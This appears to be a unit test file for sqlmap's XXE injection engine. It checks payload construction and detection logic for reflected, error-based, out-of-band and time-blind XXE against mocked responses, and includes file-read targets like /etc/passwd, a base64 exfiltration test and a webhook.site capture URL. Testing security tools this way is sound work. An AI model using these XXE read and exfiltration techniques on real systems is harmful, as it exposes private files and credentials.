#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission

Offline, deterministic tests for the XXE injection engine. Pure helpers are exercised
directly; detection tiers run against a mocked _send() so reflected/error/echo oracles
can be simulated without a live target; and crafted payloads are parsed with real lxml
to prove they are well-formed and actually expand the injected entity.
"""

import os
import re
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from _testutils import bootstrap
bootstrap()

import lib.techniques.xxe.inject as xxe
from lib.core.data import conf
from lib.core.data import kb


class TestLooksXmlAndClean(unittest.TestCase):
    def test_looks_xml(self):
        self.assertTrue(xxe._looksXml("<user><name>x</name></user>"))
        self.assertTrue(xxe._looksXml("  <?xml version='1.0'?><r/>"))
        self.assertFalse(xxe._looksXml("id=1&name=x"))
        self.assertFalse(xxe._looksXml("{\"a\": 1}"))
        self.assertFalse(xxe._looksXml(""))

    def test_clean_body_strips_marks_and_bom(self):
        conf.data = u"\ufeff<user><name>luther%s</name></user>" % (kb.customInjectionMark or "*")
        cleaned = xxe._cleanBody()
        self.assertFalse(cleaned.startswith(u"\ufeff"))
        self.assertNotIn(kb.customInjectionMark or "*", cleaned)
        self.assertTrue(cleaned.startswith("<user>"))


class TestRootName(unittest.TestCase):
    def test_plain(self):
        self.assertEqual(xxe._rootName("<user><name>x</name></user>"), "user")

    def test_with_prolog_and_comment(self):
        self.assertEqual(xxe._rootName("<?xml version='1.0'?><!-- hi --><order id='1'>x</order>"), "order")

    def test_namespaced(self):
        self.assertEqual(xxe._rootName('<soap:Envelope xmlns:soap="x"><b/></soap:Envelope>'), "soap:Envelope")

    def test_existing_doctype_skipped(self):
        self.assertEqual(xxe._rootName('<!DOCTYPE user SYSTEM "u.dtd"><user/>'), "user")


class TestBuildDoctype(unittest.TestCase):
    SUBSET = '<!ENTITY x "y">'

    def test_no_doctype_prepended(self):
        out = xxe._buildDoctype("<r>x</r>", "r", self.SUBSET)
        self.assertIn("<!DOCTYPE r [", out)
        self.assertIn(self.SUBSET, out)

    def test_after_prolog(self):
        out = xxe._buildDoctype("<?xml version='1.0'?><r>x</r>", "r", self.SUBSET)
        self.assertLess(out.index("<?xml"), out.index("<!DOCTYPE"))

    def test_existing_internal_subset_spliced(self):
        out = xxe._buildDoctype("<!DOCTYPE r [<!ELEMENT r ANY>]><r>x</r>", "r", self.SUBSET)
        self.assertEqual(out.count("<!DOCTYPE"), 1)   # no second DOCTYPE
        self.assertIn(self.SUBSET, out)

    def test_subsetless_doctype_extended(self):
        out = xxe._buildDoctype('<!DOCTYPE r SYSTEM "r.dtd"><r>x</r>', "r", self.SUBSET)
        self.assertEqual(out.count("<!DOCTYPE"), 1)   # extended, not duplicated
        self.assertIn(self.SUBSET, out)
        self.assertIn("[", out)

    def test_existing_internal_subset_with_gt_in_entity_value(self):
        # a '>' inside a quoted entity value must not fool the internal-subset splice
        out = xxe._buildDoctype('<!DOCTYPE r [<!ENTITY a "x>y">]><r>z</r>', "r", self.SUBSET)
        self.assertEqual(out.count("<!DOCTYPE"), 1)
        self.assertIn(self.SUBSET, out)

    def test_existing_external_subset(self):
        out = xxe._buildDoctype('<!DOCTYPE r SYSTEM "http://x/r.dtd"><r>z</r>', "r", self.SUBSET)
        self.assertEqual(out.count("<!DOCTYPE"), 1)
        self.assertIn("[", out)

    def test_splice_survives_quoted_bracket_close_in_subset(self):
        # a ']>' sequence inside a quoted entity value must NOT be taken as the subset close - the
        # splice still lands inside the real internal subset and produces a single valid DOCTYPE
        xml = '<!DOCTYPE r [<!ENTITY a "x]>y">]><r>z</r>'
        out = xxe._buildDoctype(xml, "r", self.SUBSET)
        self.assertEqual(out.count("<!DOCTYPE"), 1)
        self.assertIn(self.SUBSET, out)
        # our subset must be spliced BEFORE the real subset close, i.e. before the document element
        self.assertLess(out.index(self.SUBSET), out.index("<r>z</r>"))


class TestScanDoctype(unittest.TestCase):
    """Lexical DOCTYPE scanner: boundaries must be immune to quoted '>', comments and ']>' in values."""

    def test_no_doctype(self):
        self.assertIsNone(xxe._scanDoctype("<?xml version='1.0'?><r>x</r>"))

    def test_content_start_skips_doctype_with_quoted_bracket(self):
        # ']>' inside the entity value is NOT the subset end; content starts after the REAL '>'
        xml = '<!DOCTYPE r [<!ENTITY a "]>trap">]><r>real</r>'
        cs = xxe._contentStart(xml)
        self.assertEqual(xml[cs:], "<r>real</r>")

    def test_content_start_skips_doctype_with_comment(self):
        xml = '<!DOCTYPE r [<!-- ]> not the end --><!ELEMENT r ANY>]><r>real</r>'
        self.assertEqual(xml[xxe._contentStart(xml):], "<r>real</r>")

    def test_text_node_count_ignores_dtd_bracket_in_value(self):
        # the '>text<'-looking fragment is inside the DTD entity value, not a body text node
        xml = '<!DOCTYPE r [<!ENTITY a "]>x">]><r><n>luther</n></r>'
        self.assertEqual(xxe._textNodeCount(xml), 1)   # only <n>luther</n>


class TestPlaceRef(unittest.TestCase):
    def test_single_node_preserves_others(self):
        # ONE location per call - every OTHER value stays intact (no whole-document destruction)
        out = xxe._placeRef("<p><a>one</a><b>two</b></p>", "&e;")
        self.assertEqual(out.count("&e;"), 1)
        self.assertIn("&e;</a>", out)      # default: first text node
        self.assertIn("two", out)          # second field preserved

    def test_index_sweeps_each_node(self):
        xml = "<p><a>one</a><b>two</b></p>"
        self.assertEqual(xxe._textNodeCount(xml), 2)
        out1 = xxe._placeRef(xml, "&e;", index=1)
        self.assertIn("&e;</b>", out1)     # second text node targeted
        self.assertIn("one", out1)         # first field preserved

    def test_attribute_seeded_only_as_fallback(self):
        noText = '<u id="1"><c k="v"/></u>'                                 # no leaf text node
        self.assertNotIn('="&e;"', xxe._placeRef(noText, "&e;"))            # attrs off -> no seeding
        self.assertIn('="&e;"', xxe._placeRef(noText, "&e;", attrs=True))   # attrs on -> one attr seeded
        withText = '<u id="1"><n>luther</n></u>'
        seeded = xxe._placeRef(withText, "&e;", attrs=True)
        self.assertIn(">&e;<", seeded)                                      # text node preferred over attr
        self.assertIn('id="1"', seeded)                                     # attribute preserved

    def test_xmlns_preserved(self):
        out = xxe._placeRef('<soap:E xmlns:soap="ns"><b>x</b></soap:E>', "&e;", attrs=True)
        self.assertIn('xmlns:soap="ns"', out)   # namespace decl untouched

    def test_self_closing_fallback(self):
        out = xxe._placeRef("<r/>", "&e;")
        self.assertIn("&e;", out)
        self.assertIn("</r>", out)

    def test_empty_element_fallback(self):
        out = xxe._placeRef("<r></r>", "&e;")
        self.assertIn("<r>&e;</r>", out)


class TestGuards(unittest.TestCase):
    def test_echoed(self):
        self.assertTrue(xxe._echoed("... <!DOCTYPE r [ ... "))
        self.assertTrue(xxe._echoed("mirror <!ENTITY x ..."))
        self.assertFalse(xxe._echoed("Hello, expanded value!"))

    def test_echoed_escaped_forms(self):
        # a debug endpoint that reflects the body in escaped form is still an echo
        self.assertTrue(xxe._echoed("You sent: &lt;!DOCTYPE r [&lt;!ENTITY e ..."))   # HTML-entity
        self.assertTrue(xxe._echoed("You sent: %3C!ENTITY e ..."))                     # percent-encoded
        self.assertTrue(xxe._echoed("You sent: &#x3c;!DOCTYPE ..."))                   # hex numeric
        self.assertTrue(xxe._echoed("json {\\u003c!ENTITY e ...}"))                    # JSON \\u escape
        self.assertFalse(xxe._echoed("result: sentineltoken1"))                        # pure expanded value

    def test_fingerprint(self):
        self.assertIsNotNone(xxe._fingerprint('failed to load external entity "file:///x"'))
        self.assertIsNotNone(xxe._fingerprint('failed to load "file:///x": No such file'))  # PHP form
        self.assertIsNotNone(xxe._fingerprint("org.xml.sax.SAXParseException: DOCTYPE"))
        self.assertIsNone(xxe._fingerprint("perfectly normal response"))

    def test_confirm_read_baseline_guard(self):
        pattern = r"(?i)^(?:NAME|ID|VERSION)="
        page = "content:\nNAME=\"Ubuntu\"\nID=ubuntu"
        self.assertIsNotNone(xxe._confirmRead(page, pattern, baseline="unrelated"))
        # a line already present in the baseline must not count as a read
        self.assertIsNone(xxe._confirmRead("NAME=\"Ubuntu\"", pattern, baseline="NAME=\"Ubuntu\""))


class TestLocalDtdPayloads(unittest.TestCase):
    def test_shapes(self):
        path = "file:///x/fonts.dtd"
        for xml in ("<r>1</r>", '<?xml version="1.0"?><r>1</r>', "<!DOCTYPE r><r>1</r>", '<!DOCTYPE r SYSTEM "r.dtd"><r>1</r>'):
            payloads = list(xxe._localDtdPayloads(xml, "r", path, "constant", "CONTENT"))
            self.assertEqual(len(payloads), 2)
            for payload, reference in payloads:
                self.assertEqual(payload.count("<!DOCTYPE"), 1)
                self.assertIn("'aaa)>CONTENT<!ELEMENT aa (bb'", payload)
                self.assertIn(reference, payload)
            self.assertIn('<!DOCTYPE r SYSTEM "%s" [' % path, payloads[1][0])

        # Note: declarations of the document itself have to stay
        self.assertEqual(len(list(xxe._localDtdPayloads("<!DOCTYPE r [<!ENTITY a 'b'>]><r>&a;</r>", "r", path, "ISOamso", "CONTENT"))), 1)


class TestOobToggle(unittest.TestCase):
    def test_oob_enabled_default(self):
        conf.oobServer = None
        self.assertTrue(xxe._oobEnabled())

    def test_oob_disabled_sentinels(self):
        for sentinel in ("none", "off", "0", "No", "DISABLE", "false"):
            conf.oobServer = sentinel
            self.assertFalse(xxe._oobEnabled(), "'%s' should disable OOB" % sentinel)
        conf.oobServer = None

    def test_oob_custom_server_enabled(self):
        conf.oobServer = "myinteractsh.example.com"
        self.assertTrue(xxe._oobEnabled())
        conf.oobServer = None


class TestOobConsent(unittest.TestCase):
    """No third-party OOB without explicit opt-in: --oob-server none disables it,
    an explicit server opts in, and an unset server under --batch defaults to NO."""

    def setUp(self):
        self._batch = conf.get("batch")
        conf.batch = True
        xxe._OOB_CONSENT = None

    def tearDown(self):
        conf.batch = self._batch
        conf.oobServer = None
        xxe._OOB_CONSENT = None

    def test_none_denies(self):
        conf.oobServer = "none"
        self.assertFalse(xxe._oobConsent())

    def test_explicit_server_opts_in(self):
        conf.oobServer = "my.interactsh.example"
        self.assertTrue(xxe._oobConsent())

    def test_unset_under_batch_defaults_no(self):
        conf.oobServer = None
        self.assertFalse(xxe._oobConsent())   # readInput returns the 'N' default under --batch


class TestPathNorm(unittest.TestCase):
    def test_unix(self):
        self.assertEqual(xxe._toSystemId("/etc/passwd"), "file:///etc/passwd")
        self.assertEqual(xxe._toResource("/etc/passwd"), "/etc/passwd")

    def test_windows(self):
        self.assertEqual(xxe._toSystemId("C:\\Windows\\win.ini"), "file:///C:/Windows/win.ini")
        self.assertEqual(xxe._toResource("C:\\Windows\\win.ini"), "C:/Windows/win.ini")

    def test_already_uri(self):
        self.assertEqual(xxe._toSystemId("file:///etc/passwd"), "file:///etc/passwd")
        self.assertEqual(xxe._toSystemId("php://filter/x"), "php://filter/x")
        self.assertEqual(xxe._toResource("file:///etc/passwd"), "/etc/passwd")


class TestMarkerHonored(unittest.TestCase):
    def tearDown(self):
        xxe._MARKER = None

    def test_place_ref_honors_marker(self):
        xxe._MARKER = "xxemarkzzzz"
        out = xxe._placeRef("<u><n>xxemarkzzzz</n><m>other</m></u>", "&e;")
        self.assertIn("<n>&e;</n>", out)
        self.assertIn("<m>other</m>", out)          # other node left intact
        self.assertNotIn("xxemarkzzzz", out)

    def test_clean_body_sets_marker_on_user_marks(self):
        conf.data = "<u><n>luther%s</n></u>" % (kb.customInjectionMark or "*")
        kb.processUserMarks = True
        try:
            cleaned = xxe._cleanBody()
            self.assertIsNotNone(xxe._MARKER)
            self.assertIn(xxe._MARKER, cleaned)
        finally:
            kb.processUserMarks = False
            xxe._MARKER = None

    def test_clean_body_recovers_marker_stripped_by_target_processing(self):
        from lib.core.enums import PLACE
        mark = kb.customInjectionMark or "*"
        saved = (conf.get("data"), conf.get("parameters"), kb.get("processUserMarks"))
        try:
            conf.parameters = {PLACE.CUSTOM_POST: "<u><n>1</n><m>2%s</m></u>" % mark}
            conf.data = "<u><n>1</n><m>2</m></u>"       # target.py stripped the custom mark already
            kb.processUserMarks = True
            cleaned = xxe._cleanBody()
            self.assertIsNotNone(xxe._MARKER)
            self.assertIn("<m>2%s</m>" % xxe._MARKER, cleaned)
            self.assertIn("<n>1</n>", cleaned)
        finally:
            conf.data, conf.parameters, kb.processUserMarks = saved
            xxe._MARKER = None


class TestReportMethod(unittest.TestCase):
    def test_report_uses_conf_method(self):
        captured = []

        class _Dumper(object):
            def singleString(self, data, content_type=None):
                captured.append(data)

        old_dumper, old_method, old_beep = conf.get("dumper"), conf.get("method"), conf.get("beep")
        conf.dumper, conf.method, conf.beep = _Dumper(), "PUT", False
        try:
            xxe._report("Title", "Payload")
        finally:
            conf.dumper, conf.method, conf.beep = old_dumper, old_method, old_beep
        self.assertIn("Parameter: XML body (PUT)", captured[0])
        self.assertIn("Type: XXE injection", captured[0])   # default vuln type

    def test_xxe_internal_entity_is_not_reported_as_xxe(self):
        # internal-only general-entity expansion is a parser-configuration weakness, NOT confirmed
        # XXE (which needs external resolution) - it must carry a distinct, weaker vuln type
        captured = []

        class _Dumper(object):
            def singleString(self, data, content_type=None):
                captured.append(data)

        old_dumper, old_method, old_beep = conf.get("dumper"), conf.get("method"), conf.get("beep")
        conf.dumper, conf.method, conf.beep = _Dumper(), "POST", False
        try:
            xxe._report("DTD/internal general entity expansion enabled", "&e;", vulnType="XML parser configuration")
        finally:
            conf.dumper, conf.method, conf.beep = old_dumper, old_method, old_beep
        self.assertIn("Type: XML parser configuration", captured[0])
        self.assertNotIn("Type: XXE injection", captured[0])


class TestHarvestFiles(unittest.TestCase):
    def test_harvest_collects_dedups_and_skips_empty(self):
        # simulate a target that returns real content for two files, an empty read for
        # one (skipped), and an identical stub for the rest (deduped to a single entry)
        def _fake(xml, rootName, path):
            if path == "/etc/passwd":
                return "root:x:0:0:root:/root:/bin/sh\n", "PAYLOAD-passwd"
            if path == "/etc/hostname":
                return "host01\n", "PAYLOAD-hostname"
            if path == "/etc/hosts":
                return "   ", "PAYLOAD-empty"   # whitespace-only -> skipped
            return "same stub", "PAYLOAD-stub"  # identical for every other path -> deduped

        old = xxe._tryInbandFileRead
        xxe._tryInbandFileRead = _fake
        try:
            harvested = xxe._harvestFiles("<user><name>x</name></user>", "user")
        finally:
            xxe._tryInbandFileRead = old

        paths = [p for p, _, _ in harvested]
        self.assertIn("/etc/passwd", paths)
        self.assertIn("/etc/hostname", paths)
        self.assertNotIn("/etc/hosts", paths)          # empty read skipped
        self.assertEqual(paths.count("/etc/passwd"), 1)
        self.assertEqual(sum(1 for c in (c for _, c, _ in harvested) if c == "same stub"), 1)  # stub deduped


class TestOobBase64Capture(unittest.TestCase):
    def test_path_capture_survives_plus_slash_equals(self):
        import base64
        from lib.core.convert import getText, decodeBase64
        marker = "mk12345678"
        raw = b">>>\xff\xfe some + / = data =="
        blob = getText(base64.b64encode(raw))
        self.assertTrue(any(c in blob for c in "+/="))   # ensure the risky chars are present
        url = "http://webhook.site/tok/%s/%s" % (marker, blob)   # base64 in the PATH
        m = re.search(r"/%s/([A-Za-z0-9+/=]+)" % re.escape(marker), url)
        self.assertIsNotNone(m)
        self.assertEqual(m.group(1), blob)
        self.assertEqual(decodeBase64(m.group(1)), raw)


class TestDetectionMocked(unittest.TestCase):
    def setUp(self):
        self._send = xxe._send
        xxe.SENTINEL = "sentineltoken1"

    def tearDown(self):
        xxe._send = self._send

    def test_internal_reflected_positive(self):
        xxe._send = lambda body: "Hello, %s! (parsed)" % (xxe.SENTINEL if re.search(r">\s*&\w+;", body) else "")
        payload, _ = xxe._tryInternal("<u><n>luther</n></u>", "u", baseline="Hello, luther!")
        self.assertIsNotNone(payload)

    def test_inband_read_rejects_html_escaped_entity_reflection(self):
        # the app HTML-escapes the reflected entity reference (&amp;<ent>;) between the markers: that is
        # reflection, NOT an expanded file read - the random entity name survives de-escaping, so it
        # must be rejected (the P0-5 false positive that fabricated 'file contents')
        import re as _re

        def mock(body):
            m = _re.search(r"<!ENTITY (\w+) SYSTEM", body)
            ent = m.group(1) if m else "e"
            mk = _re.search(r'(\w{8})&' + _re.escape(ent) + r';(\w{8})', body)   # markers around the ref
            if mk:
                m1, m2 = mk.group(1), mk.group(2)
                return "%s&amp;%s;%s" % (m1, ent, m2)     # ESCAPED reflection, not file content
            return "no match"

        xxe._send = mock
        content, _ = xxe._tryInbandFileRead("<u><n>x</n></u>", "u", "/etc/passwd")
        self.assertIsNone(content)

    def test_inband_read_accepts_genuine_expansion(self):
        # a genuine file read: the requested path returns real content, a NONEXISTENT path returns
        # something different -> the matched control passes and the content is accepted
        import re as _re

        def mock(body):
            mk = _re.search(r'(\w{8})&\w+;(\w{8})', body)
            if not (mk and "SYSTEM" in body and "php://filter" not in body):
                return "nope"
            if "/etc/passwd" in body:
                return "%sroot:x:0:0:root:/root:/bin/bash%s" % (mk.group(1), mk.group(2))
            return "%s%s" % (mk.group(1), mk.group(2))       # nonexistent path -> empty between markers

        xxe._send = mock
        content, _ = xxe._tryInbandFileRead("<u><n>x</n></u>", "u", "/etc/passwd")
        self.assertEqual(content, "root:x:0:0:root:/root:/bin/bash")

    def test_inband_read_rejects_path_independent_placeholder(self):
        # P0-2: a gateway returns a FIXED placeholder for every path (real + nonexistent). The matched
        # control sees identical content and rejects it as not-genuine file contents.
        import re as _re

        def mock(body):
            mk = _re.search(r'(\w{8})&\w+;(\w{8})', body)
            if not (mk and "SYSTEM" in body and "php://filter" not in body):
                return "nope"
            return "%s[external entity disabled]%s" % (mk.group(1), mk.group(2))   # same for ANY path

        xxe._send = mock
        content, _ = xxe._tryInbandFileRead("<u><n>x</n></u>", "u", "/etc/passwd")
        self.assertIsNone(content)

    def test_internal_echo_rejected(self):
        # endpoint mirrors the raw body back (never parses) -> must NOT be a hit
        xxe._send = lambda body: "You sent: %s" % body
        payload, _ = xxe._tryInternal("<u><n>luther</n></u>", "u", baseline="You sent: <u><n>luther</n></u>")
        self.assertIsNone(payload)

    def test_internal_baseline_contains_sentinel_rejected(self):
        xxe._send = lambda body: "Hello, %s!" % xxe.SENTINEL
        payload, _ = xxe._tryInternal("<u><n>luther</n></u>", "u", baseline="already %s here" % xxe.SENTINEL)
        self.assertIsNone(payload)

    def test_location_sweep_finds_non_first_leaf(self):
        # The first leaf is inside <id> which the (mock) app validates and strips; only the entity ref
        # placed in the SECOND leaf (<n>) survives and reflects. The sweep must try location #1 and the
        # engine must latch it so downstream read tiers reuse it - a fixed index=0 would be a false neg.
        xml = "<u><id>7</id><n>luther</n></u>"
        self.assertEqual(xxe._textNodeCount(xml), 2)

        def mock(body):
            # reflect the sentinel only when the entity ref sits in the second leaf (<n>&ent;</n>);
            # a ref in the first leaf (<id>&ent;</id>) is validated away and never reflects
            return ("Hello, %s!" % xxe.SENTINEL) if re.search(r"<n>\s*&\w+;", body) else "Hello, !"

        xxe._send = mock
        xxe._PLACE_INDEX = 0
        hit = None
        for i in xxe._sweepLocations(xml):
            payload, _ = xxe._tryInternal(xml, "u", baseline="Hello, luther!", index=i)
            if payload:
                hit = i
                break
        self.assertEqual(hit, 1)
        # location #0 alone (the default) must NOT reflect -> proves the sweep was necessary
        self.assertIsNone(xxe._tryInternal(xml, "u", baseline="Hello, luther!", index=0)[0])

    def test_error_based_positive(self):
        xxe._send = lambda body: ('XML error: failed to load external entity "file:///%s/nonexistent"' % xxe.SENTINEL) if "\n%xxe;" in body else "ok"
        payload, page = xxe._tryError("<u><n>x</n></u>", "u")
        self.assertIsNotNone(payload)
        self.assertIsNotNone(xxe._fingerprint(page))

    def test_error_based_echo_rejected(self):
        xxe._send = lambda body: "You sent: %s" % body   # echoes DOCTYPE/ENTITY -> _echoed guard
        payload, _ = xxe._tryError("<u><n>x</n></u>", "u")
        self.assertIsNone(payload)

    def test_unparsed_request_rejected(self):
        # pages repeating (parts of) the declaration, without any entity being referenced/expanded
        xml = "<u><n>luther</n></u>"
        fileRead = conf.get("fileRead")
        conf.fileRead = "/etc/hostname"

        def decoded(body):
            return body.decode("utf-16") if isinstance(body, bytes) and body[:2] in (b"\xff\xfe", b"\xfe\xff") else body

        def refusal(body):
            match = re.search(r"""<!ENTITY %? ?(\w+) (?:SYSTEM |PUBLIC "[^"]+" )?"([^"]*)""", decoded(body))
            return "EntitiesForbidden(name='%s', system_id='%s', public_id=None)" % match.groups() if match else "ok"

        def stripped(regex):
            return lambda body: "You sent: %s" % re.sub(regex, "", decoded(body))

        try:
            for mock in (refusal, stripped(r"[^\w /:]"), stripped(r"[<>&!%]")):
                xxe._send = mock
                self.assertIsNone(xxe._tryInternal(xml, "u", baseline="")[0])
                self.assertIsNone(xxe._tryError(xml, "u")[0])
                self.assertIsNone(xxe._tryLocalDtd(xml, "u")[0])
                self.assertIsNone(xxe._tryEvasions(xml, "u", baseline="")[0])
                self.assertIsNone(xxe._tryErrorExfil(xml, "u")[0])
        finally:
            conf.fileRead = fileRead

    def test_time_based_tarpit_rejected(self):
        _timed, timeout, retries = xxe._timed, conf.timeout, conf.retries
        conf.timeout, conf.retries = 30, 0
        try:
            xxe._timed = lambda body, timeout: 12 if "http://" in body else 0.1
            self.assertIsNone(xxe._tryTimeBlind("<u><n>x</n></u>", "u"))
            xxe._timed = lambda body, timeout: 12 if "http://192.0.2.1/" in body else 0.1
            self.assertIsNotNone(xxe._tryTimeBlind("<u><n>x</n></u>", "u"))
        finally:
            xxe._timed, conf.timeout, conf.retries = _timed, timeout, retries

    def test_error_exfil_extraction_base64(self):
        import base64
        from lib.core.convert import getText
        secret = getText(base64.b64encode(b"root:x:0:0:root:/root:/bin/sh"))

        def mock(body):
            m = re.search(r'file:///(\w+)/&#x25;file;', body) or re.search(r'file:///(\w+)/%file;', body)
            marker = m.group(1) if m else "zzz"
            return 'failed to load "file:///%s/%s"' % (marker, secret) if "\n%local_dtd;" in body else "ok"

        xxe._send = mock
        conf.fileRead = "/etc/passwd"
        try:
            content, name = xxe._tryErrorExfil("<u><n>x</n></u>", "u")
        finally:
            conf.fileRead = None
        self.assertEqual(name, "/etc/passwd")
        self.assertIn("root:x:0:0", content or "")

    def test_error_exfil_rejects_echoed_or_unexpanded_payload(self):
        # An endpoint that echoes the XML body (or reports the unexpanded external entity URL) must not
        # be reported as a successful file read.
        xxe._send = lambda body: "You sent: %s" % body
        conf.fileRead = "/etc/passwd"
        try:
            self.assertIsNone(xxe._tryErrorExfil("<u><n>x</n></u>", "u")[0])
        finally:
            conf.fileRead = None

        def reflectUrl(body):
            m = re.search(r'file:///(\w+)/', body)
            return 'failed to load "file:///%s/&#x25;file;"' % (m.group(1) if m else "zzz")

        xxe._send = reflectUrl
        conf.fileRead = "/etc/passwd"
        try:
            self.assertIsNone(xxe._tryErrorExfil("<u><n>x</n></u>", "u")[0])
        finally:
            conf.fileRead = None


class TestRealXmlPayloads(unittest.TestCase):
    """Prove crafted payloads are well-formed and actually expand the entity."""

    @staticmethod
    def _expand(payload):
        try:
            from lxml import etree
        except ImportError:
            raise unittest.SkipTest("lxml not available")
        parser = etree.XMLParser(resolve_entities=True, load_dtd=True, no_network=True, huge_tree=False)
        doc = etree.fromstring(payload.encode("utf-8"), parser)
        return "".join(doc.itertext())

    def test_internal_entity_expands(self):
        xxe.SENTINEL = "realxmlsentinel"
        ent = "abcd"
        subset = '<!ENTITY %s "%s">' % (ent, xxe.SENTINEL)
        payload = xxe._placeRef(xxe._buildDoctype("<u><n>luther</n></u>", "u", subset), "&%s;" % ent)
        self.assertIn(xxe.SENTINEL, self._expand(payload))

    def test_internal_entity_expands_with_existing_doctype(self):
        xxe.SENTINEL = "realxmlsentinel2"
        ent = "efgh"
        subset = '<!ENTITY %s "%s">' % (ent, xxe.SENTINEL)
        base = '<?xml version="1.0"?><!DOCTYPE u [<!ELEMENT n ANY>]><u><n>luther</n></u>'
        payload = xxe._placeRef(xxe._buildDoctype(base, "u", subset), "&%s;" % ent)
        self.assertIn(xxe.SENTINEL, self._expand(payload))

    def test_attribute_entity_expands(self):
        xxe.SENTINEL = "attrsentinel"
        ent = "ijkl"
        subset = '<!ENTITY %s "%s">' % (ent, xxe.SENTINEL)
        payload = xxe._placeRef(xxe._buildDoctype('<u id="1"><n>x</n></u>', "u", subset), "&%s;" % ent, attrs=True)
        self.assertIn(xxe.SENTINEL, self._expand(payload))


if __name__ == "__main__":
    unittest.main()
